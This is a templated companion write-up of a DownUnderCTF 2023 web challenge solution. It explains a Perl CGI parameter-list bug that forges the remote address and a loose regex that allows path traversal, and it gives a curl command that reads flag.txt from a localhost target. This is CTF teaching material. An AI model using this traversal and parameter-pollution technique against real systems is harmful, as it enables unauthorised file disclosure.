# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A6CFE56F5472A60`
> Repository: downunderctf/Challenges_2023_Public
> Original path: web/cgi-fridays/solution/solve.sh
> Source: https://github.com/downunderctf/Challenges_2023_Public/blob/b48f83db2984bc7fa2ec7879a32d7efb1be8d333/web/cgi-fridays/solution/solve.sh
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Challenges 2023 Public
**Difficulty:** 

## Description

Bug #1 $q->param('page') can return a list if we supply more than 1 page. This means we can forge the value of $remote_addr to be whatever we want since this list expands in the function args.  Bug #2 The regex /^stat|io|maps$/ only checks if io is in the string. So we can provide a path on the fs that contains the string 'io'. I use /sys/module/vfio in the solution.

## Concept

Bug #1 $q->param('page') can return a list if we supply more than 1 page. This means we can forge the value of $remote_addr to be whatever we want since this list expands in the function args.  Bug #2 The regex /^stat|io|maps$/ only checks if io is in the string. So we can provide a path on the fs that contains the string 'io'. I use /sys/module/vfio in the solution.

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- web_exploitation

## Tools

curl

## Phases

### analysis: Review the documented script

Bug #1 $q->param('page') can return a list if we supply more than 1 page. This means we can forge the value of $remote_addr to be whatever we want since this list expands in the function args.  Bug #2 The regex /^stat|io|maps$/ only checks if io is in the string. So we can provide a path on the fs that contains the string 'io'. I use /sys/module/vfio in the solution.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```bash
# Bug #1
# $q->param('page') can return a list if we supply more than 1 page. This
# means we can forge the value of $remote_addr to be whatever we want since
# this list expands in the function args.
#
# Bug #2
# The regex /^stat|io|maps$/ only checks if io is in the string. So we
# can provide a path on the fs that contains the string 'io'. I use
# /sys/module/vfio in the solution.

curl 'http://localhost:5000/?page=../../sys/module/vfio/../../../flag.txt&page=127.0.0.1' | grep DUCTF
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `downunderctf/Challenges_2023_Public`
- Path: `web/cgi-fridays/solution/solve.sh`
- Commit: `b48f83db2984bc7fa2ec7879a32d7efb1be8d333`
- URL: https://github.com/downunderctf/Challenges_2023_Public/blob/b48f83db2984bc7fa2ec7879a32d7efb1be8d333/web/cgi-fridays/solution/solve.sh

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
